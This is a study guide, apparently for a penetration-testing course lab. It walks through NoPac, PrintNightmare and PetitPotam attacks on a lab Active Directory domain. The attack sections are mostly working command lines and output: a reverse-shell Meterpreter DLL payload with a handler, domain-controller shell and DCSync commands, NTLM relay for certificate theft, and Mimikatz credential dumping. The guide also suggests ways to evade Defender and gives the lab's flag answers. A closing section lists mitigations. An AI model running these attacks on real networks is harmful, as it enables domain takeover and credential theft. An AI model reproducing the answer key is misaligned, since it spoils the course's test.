---
tags:
  - cpts
  - active-directory
  - bleeding-edge
  - nopac
  - printnightmare
  - petitpotam
  - adcs
date: "2026-08-14"
status: complete
difficulty: expert
---

# ⚡ Bleeding Edge Vulnerabilities

> [!ABSTRACT] Objective
> Master the latest and most critical Active Directory attack vectors (NoPac, PrintNightmare, PetitPotam) to achieve rapid domain compromise from standard user accounts or unauthenticated access.

> [!INFO] Strategic Context
> **Bleeding Edge Vulnerabilities** represent recently disclosed attack vectors that many organizations have not yet patched. These techniques provide opportunities for rapid domain compromise.
> 
> **Attack Chain Context:**
> ```text
> Standard User Access → Bleeding Edge Exploitation → Domain Controller Compromise → Full Domain Control
>    (Initial Access)       (Recent CVEs)            (SYSTEM/Admin Rights)        (Enterprise Owned)
> ```
> 
> **Critical Characteristics:**
> - **Recent vulnerabilities:** Released within 6-9 months (as of module writing).
> - **High impact:** Direct path to Domain Controller compromise.
> - **Low privilege requirement:** Standard domain user or unauthenticated access.
> - **Patch management gap:** Many organizations are slow to deploy patches for these specific CVEs.

---

## 🎭 NoPac (SamAccountName Spoofing)

> [!BUG] Vulnerability Overview (CVE Breakdown)
> | CVE | Description | Impact |
> |---|---|---|
> | **CVE-2021-42278** | Security Account Manager (SAM) bypass vulnerability | Allows `sAMAccountName` manipulation. |
> | **CVE-2021-42287** | Kerberos Privilege Attribute Certificate (PAC) vulnerability in ADDS | Enables privilege escalation via ticket spoofing. |

> [!INFO] Attack Methodology
> 1. **Machine Account Creation:** Add new computer account to domain (default quota: 10).
> 2. **Name Spoofing:** Change `sAMAccountName` to match Domain Controller.
> 3. **Kerberos Exploitation:** Request tickets using spoofed identity.
> 4. **Privilege Escalation:** Obtain SYSTEM-level access on Domain Controller.

### Prerequisites and Environment Setup

> [!EXAMPLE] Tool Installation
> ```bash
> # Install Impacket (required dependency)
> git clone https://github.com/SecureAuthCorp/impacket.git
> cd impacket
> python3 setup.py install
> 
> # Clone NoPac exploit repository
> git clone https://github.com/Ridter/noPac.git
> cd noPac
> ```

> [!CHECK] Attack Requirements
> - **Domain credentials:** Standard domain user account.
> - **Machine quota:** `ms-DS-MachineAccountQuota` > 0 (default: 10).
> - **Network access:** Connectivity to Domain Controller.
> - **Tool dependencies:** Impacket toolkit properly installed.

### Vulnerability Assessment

> [!EXAMPLE] Scanning for NoPac Vulnerability
> ```bash
> # Check if target is vulnerable to NoPac
> sudo python3 scanner.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -use-ldap
> ```

> [!QUOTE] Expected Output (Vulnerable System)
> ```text
> [*] Current ms-DS-MachineAccountQuota = 10
> [*] Got TGT with PAC from 172.16.5.5. Ticket size 1484
> [*] Got TGT from ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL. Ticket size 663
> ```

> [!ATTENTION] Key Vulnerability Indicators
> - **Successful TGT retrieval:** Indicates vulnerable Kerberos implementation.
> - **Machine account quota:** Non-zero value allows attack execution.
> - **PAC validation:** Vulnerable PAC handling mechanism present.

### Exploitation Methods

> [!EXAMPLE] Method 1: Interactive Shell Access
> ```bash
> # Obtain SYSTEM shell on Domain Controller
> sudo python3 noPac.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 -dc-ip 172.16.5.5 -dc-host ACADEMY-EA-DC01 -shell --impersonate administrator -use-ldap
> ```

> [!QUOTE] Complete Attack Output
> ```text
> [*] Current ms-DS-MachineAccountQuota = 10
> [*] Selected Target ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL
> [*] will try to impersonat administrator
> [*] Adding Computer Account "WIN-LWJFQMAXRVN$"
> [*] MachineAccount "WIN-LWJFQMAXRVN$" password = &A#x8X^5iLva
> [*] Successfully added machine account WIN-LWJFQMAXRVN$ with password &A#x8X^5iLva.
> [*] WIN-LWJFQMAXRVN$ sAMAccountName == ACADEMY-EA-DC01
> [*] Saving ticket in ACADEMY-EA-DC01.ccache
> [*] Resting the machine account to WIN-LWJFQMAXRVN$
> [*] Restored WIN-LWJFQMAXRVN$ sAMAccountName to original value
> [*] Using TGT from cache
> [*] Impersonating administrator
> [*] 	Requesting S4U2self
> [*] Saving ticket in administrator.ccache
> [*] Exploiting..
> [!] Launching semi-interactive shell - Careful what you execute
> C:\Windows\system32>
> ```

> [!EXAMPLE] Method 2: DCSync Attack
> ```bash
> # Perform DCSync to extract administrator hash
> sudo python3 noPac.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 -dc-ip 172.16.5.5 -dc-host ACADEMY-EA-DC01 --impersonate administrator -use-ldap -dump -just-dc-user INLANEFREIGHT/administrator
> ```

> [!QUOTE] DCSync Output
> ```text
> [*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
> [*] Using the DRSUAPI method to get NTDS.DIT secrets
> inlanefreight.local\administrator:500:aad3b435b51404eeaad3b435b51404ee:88ad09182de639ccc6579eb0849751cf:::
> [*] Kerberos keys grabbed
> inlanefreight.local\administrator:aes256-cts-hmac-sha1-96:de0aa78a8b9d622d3495315709ac3cb826d97a318ff4fe597da72905015e27b6
> ```

> [!WARNING] Post-Exploitation & OPSEC Considerations
> - **Ticket Management:** Check for saved ccache files (`ls -la *.ccache`).
> - **Semi-interactive shells:** `SMBExec.py` creates noticeable artifacts.
> - **Service creation:** `BTOBTO` and `BTOBO` services created during execution.
> - **Batch file execution:** `execute.bat` files created and deleted for each command.
> - **AV/EDR detection:** Shell establishment may trigger security alerts.

---

## 🖨️ PrintNightmare

> [!BUG] Vulnerability Overview (CVE Details)
> | CVE | Description | Impact |
> |---|---|---|
> | **CVE-2021-34527** | Windows Print Spooler remote code execution vulnerability | RCE with SYSTEM privileges. |
> | **CVE-2021-1675** | Windows Print Spooler privilege escalation vulnerability | Local and remote privilege escalation. |

> [!CHECK] Attack Prerequisites
> - **Print Spooler service:** Must be running on target (default on all Windows).
> - **Domain credentials:** Standard domain user access required.
> - **Network connectivity:** Access to target Domain Controller.
> - **Exploit dependencies:** Cube0x0's modified Impacket version.

### Environment Setup and Dependencies

> [!EXAMPLE] Tool Installation
> ```bash
> # Clone the exploit repository
> git clone https://github.com/cube0x0/CVE-2021-1675.git
> 
> # Install cube0x0's modified Impacket (CRITICAL for exploit success)
> pip3 uninstall impacket
> git clone https://github.com/cube0x0/impacket
> cd impacket
> python3 ./setup.py install
> ```

> [!EXAMPLE] Service Enumeration
> ```bash
> # Check for Print System protocols on target
> rpcdump.py @172.16.5.5 | egrep 'MS-RPRN|MS-PAR'
> 
> # Expected output:
> # Protocol: [MS-PAR]: Print System Asynchronous Remote Protocol 
> # Protocol: [MS-RPRN]: Print System Remote Protocol 
> ```

### Exploit Execution Workflow

> [!EXAMPLE] Step 1: Payload Generation
> ```bash
> # Create malicious DLL payload
> msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.5.225 LPORT=8080 -f dll > backupscript.dll
> ```

> [!EXAMPLE] Step 2: SMB Share Hosting
> ```bash
> # Host payload on SMB share
> sudo smbserver.py -smb2support CompData /path/to/backupscript.dll
> ```

> [!EXAMPLE] Step 3: Metasploit Handler Configuration
> ```bash
> # Start Metasploit and configure handler
> msfconsole
> use exploit/multi/handler
> set PAYLOAD windows/x64/meterpreter/reverse_tcp
> set LHOST 172.16.5.225
> set LPORT 8080
> run
> ```

> [!EXAMPLE] Step 4: Exploit Execution
> ```bash
> # Execute PrintNightmare exploit
> sudo python3 CVE-2021-1675.py inlanefreight.local/forend:Klmcargo2@172.16.5.5 '\\172.16.5.225\CompData\backupscript.dll'
> ```

> [!QUOTE] Attack Output
> ```text
> [*] Connecting to ncacn_np:172.16.5.5[\PIPE\spoolss]
> [+] Bind OK
> [+] pDriverPath Found C:\Windows\System32\DriverStore\FileRepository\ntprint.inf_amd64_83aa9aebf5dffc96\Amd64\UNIDRV.DLL
> [*] Executing \??\UNC\172.16.5.225\CompData\backupscript.dll
> ```

> [!SUCCESS] Step 5: SYSTEM Shell Access
> ```text
> [*] Sending stage (200262 bytes) to 172.16.5.5
> [*] Meterpreter session 1 opened (172.16.5.225:8080 -> 172.16.5.5:58048 )
> 
> (Meterpreter 1)(C:\Windows\system32) > shell
> C:\Windows\system32>whoami
> nt authority\system
> ```

> [!CAUTION] Windows Defender Considerations
> - **Service creation:** `BTOBTO` service immediately flagged by Windows Defender.
> - **Batch file execution:** `execute.bat` files trigger malicious behavior detection.
> - **Payload deployment:** SMB-delivered DLL payloads often detected.
> - **VirTool detection:** `MSPSEexecCommand` specifically identified by Defender.
> 
> **Evasion Strategies:** Use different payload encoders, modify exploit code, or use Living-off-the-land (LoL) techniques.

---

## 🎫 PetitPotam (MS-EFSRPC)

> [!BUG] Vulnerability Overview (CVE-2021-36942)
> - **Vulnerability Type:** LSA spoofing vulnerability.
> - **Attack Method:** NTLM relay to Active Directory Certificate Services (AD CS).
> - **Authentication Required:** None (unauthenticated attack).
> - **Impact:** Complete domain compromise via certificate abuse.
> - **Patch Status:** Patched in August 2021.

> [!CHECK] Attack Prerequisites
> - **Active Directory Certificate Services (AD CS):** Must be deployed in environment.
> - **Certificate Authority (CA):** Web Enrollment interface accessible.
> - **Network access:** Connectivity to Domain Controller and CA server.
> - **Tool requirements:** `ntlmrelayx.py` and `PetitPotam.py`.

> [!INFO] Attack Architecture Flow
> ```text
> Attacker Host → Domain Controller → Certificate Authority → Certificate Request
>      ↓               ↓                       ↓                    ↓
> PetitPotam.py → NTLM Authentication → Web Enrollment → Base64 Certificate
>      ↓                                                           ↓
> ntlmrelayx.py ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ← ←
> ```

### Exploitation Workflow

> [!EXAMPLE] Step 1: NTLM Relay Setup
> ```bash
> # Start ntlmrelayx.py targeting CA Web Enrollment
> sudo ntlmrelayx.py -debug -smb2support --target http://ACADEMY-EA-CA01.INLANEFREIGHT.LOCAL/certsrv/certfnsh.asp --adcs --template DomainController
> ```

> [!EXAMPLE] Step 2: Authentication Coercion
> ```bash
> # Execute PetitPotam to coerce DC authentication
> python3 PetitPotam.py 172.16.5.225 172.16.5.5
> ```

> [!QUOTE] PetitPotam Execution Output
> ```text
> Trying pipe lsarpc
> [-] Connecting to ncacn_np:172.16.5.5[\PIPE\lsarpc]
> [+] Connected!
> [+] Binding to c681d488-d850-11d0-8c52-00c04fd90f7e
> [+] Successfully bound!
> [-] Sending EfsRpcOpenFileRaw!
> 
> [+] Got expected ERROR_BAD_NETPATH exception!!
> [+] Attack worked!
> ```

> [!SUCCESS] Step 3: Certificate Retrieval
> **Successful NTLM Relay and Certificate Generation:**
> ```text
> [*] Authenticating against http://ACADEMY-EA-CA01.INLANEFREIGHT.LOCAL as INLANEFREIGHT/ACADEMY-EA-DC01$ SUCCEED
> [*] Generating CSR...
> [*] CSR generated!
> [*] Getting certificate...
> [*] GOT CERTIFICATE!
> [*] Base64 certificate of user ACADEMY-EA-DC01$: 
> MIIStQIBAzCCEn8GCSqGSIb3DQEHAaCCEnAEghJsMIISa...[SNIP]...IkHS2vJ51Ry4=
> ```

### Certificate-to-TGT Conversion

> [!EXAMPLE] Step 4: TGT Request with PKINIT
> ```bash
> # Use obtained certificate to request TGT
> python3 /opt/PKINITtools/gettgtpkinit.py INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01\$ -pfx-base64 MIIStQIBAzCCEn8GCSqGSI...SNIP...CKBdGmY= dc01.ccache
> ```

> [!QUOTE] TGT Generation Output
> ```text
> 2022-04-05 15:56:33,239 minikerberos INFO     Loading certificate and key from file
> 2022-04-05 15:56:33,362 minikerberos INFO     Requesting TGT
> 2022-04-05 15:56:33,395 minikerberos INFO     AS-REP encryption key (you might need this later):
> 70f805f9c91ca91836b670447facb099b4b2b7cd5b762386b3369aa16d912275
> 2022-04-05 15:56:33,401 minikerberos INFO     Saved TGT to file
> ```

> [!EXAMPLE] Step 5: Environment Configuration and DCSync
> ```bash
> # Set Kerberos ccache environment variable
> export KRB5CCNAME=dc01.ccache
> 
> # Perform DCSync attack with obtained TGT
> secretsdump.py -just-dc-user INLANEFREIGHT/administrator -k -no-pass "ACADEMY-EA-DC01$"@ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL
> ```

> [!QUOTE] DCSync Results
> ```text
> [*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
> inlanefreight.local\administrator:500:aad3b435b51404eeaad3b435b51404ee:88ad09182de639ccc6579eb0849751cf:::
> ```

### Alternative Attack Paths

> [!ATTENTION] Method 1: Direct Hash Extraction with getnthash.py
> ```bash
> # Extract NT hash using U2U and PAC decryption
> python /opt/PKINITtools/getnthash.py -key 70f805f9c91ca91836b670447facb099b4b2b7cd5b762386b3369aa16d912275 INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01$
> 
> # Use extracted hash for DCSync
> secretsdump.py -just-dc-user INLANEFREIGHT/administrator "ACADEMY-EA-DC01$"@172.16.5.5 -hashes aad3c435b514a4eeaad3b435b51404fe:313b6f423cd1ee07e91315b4919fb4ba
> ```

> [!ATTENTION] Method 2: Windows Rubeus Pass-the-Ticket
> ```powershell
> # Use certificate with Rubeus for TGT request and PTT
> .\Rubeus.exe asktgt /user:ACADEMY-EA-DC01$ /certificate:MIIStQIBAzC...SNIP...IkHS2vJ51Ry4= /ptt
> 
> # Verify ticket import
> klist
> 
> # Perform DCSync with Mimikatz
> .\mimikatz.exe
> mimikatz # lsadump::dcsync /user:inlanefreight\krbtgt
> ```

---

## 🎯 HTB Academy Lab Solutions

> [!INFO] Lab Environment Details
> - **Attack Host:** ATTACK01 (SSH access with `htb-student:HTB_@cademy_stdnt!`)
> - **Target Domain:** INLANEFREIGHT.LOCAL
> - **Domain Controller:** 172.16.5.5
> - **Available Credentials:** `forend:Klmcargo2`

> [!SUCCESS] Question 1: NoPac CVEs
> **Question:** "Which two CVEs indicate NoPac.py may work? (Format: ####-#####&####-#####, no spaces)"
> 
> **Explanation:**
> - **CVE-2021-42278:** SAM bypass allowing `sAMAccountName` manipulation.
> - **CVE-2021-42287:** Kerberos PAC vulnerability enabling privilege escalation.
> 
> **✅ Answer:** `2021-42278&2021-42287`

> [!SUCCESS] Question 2: DC01 Shell & Flag Retrieval
> **Question:** "Apply what was taught in this section to gain a shell on DC01. Submit the contents of flag.txt located in the DailyTasks directory on the Administrator's desktop."
> 
> **Step-by-Step Solution:**
> ```bash
> # 1. SSH to Attack Host
> ssh htb-student@<target-ip>
> 
> # 2. Navigate to NoPac Directory
> cd /opt/noPac
> 
> # 3. Scan for Vulnerability
> sudo python3 scanner.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -use-ldap
> 
> # 4. Execute NoPac for Shell Access
> sudo python3 noPac.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 -dc-ip 172.16.5.5 -dc-host ACADEMY-EA-DC01 -shell --impersonate administrator -use-ldap
> ```
> 
> **Flag Retrieval (Inside Shell):**
> ```cmd
> C:\Windows\system32> cd C:\Users\Administrator\Desktop\DailyTasks
> C:\Users\Administrator\Desktop\DailyTasks> type flag.txt
> D0ntSl@ckonN0P@c!
> ```
> 
> **✅ Answer:** `D0ntSl@ckonN0P@c!`

---

## 🛡️ Defensive Measures and Mitigations

> [!CHECK] NoPac Mitigations
> **Immediate Actions:**
> ```powershell
> # Set ms-DS-MachineAccountQuota to 0 (prevents machine account addition)
> Set-ADDomain -Identity "DC=inlanefreight,DC=local" -MachineAccountQuota 0
> 
> # Monitor for suspicious machine account creation
> Get-ADComputer -Filter {Created -gt (Get-Date).AddDays(-1)} -Properties Created | Select Name, Created
> ```
> **Long-term Hardening:**
> - Apply CVE-2021-42278 and CVE-2021-42287 patches immediately.
> - Implement SIEM rules for `sAMAccountName` modifications.

> [!CHECK] PrintNightmare Mitigations
> **Service Hardening:**
> ```powershell
> # Disable Print Spooler service on non-print servers
> Stop-Service -Name "Spooler" -Force
> Set-Service -Name "Spooler" -StartupType Disabled
> ```
> **Group Policy Configuration:**
> - Restrict print driver installation to administrators only.
> - Disable "Point and Print" functionality via GPO.

> [!CHECK] PetitPotam Mitigations
> **Certificate Services Hardening:**
> - Enable Extended Protection for Authentication.
> - Configure CA Web Enrollment for HTTPS only.
> - Disable NTLM authentication for Domain Controllers where possible.
> 
> **Network Controls:**
> - Implement SMB signing and channel binding to prevent NTLM relay.
> - Review and harden certificate templates (prevent ESC1/ESC6).

---

## 🧠 Key Takeaways

> [!TLDR] Technical Mastery & Professional Skills
> - **Bleeding Edge Exploitation:** Proficiency with latest AD attack vectors (NoPac, PrintNightmare, PetitPotam).
> - **Multi-Vector Attacks:** Understanding of various domain compromise paths (SAM spoofing, Spooler RCE, NTLM Relay).
> - **Certificate Abuse:** Advanced PKI and ADCS exploitation techniques (PKINIT, TGT requests).
> - **Rapid Adaptation:** Ability to quickly implement new attack techniques and prioritize patching based on risk.
> 
> **Attack Methodology Mastery:**
> ```text
> Vulnerability Research → Tool Setup → Target Assessment → Exploitation → Domain Compromise
>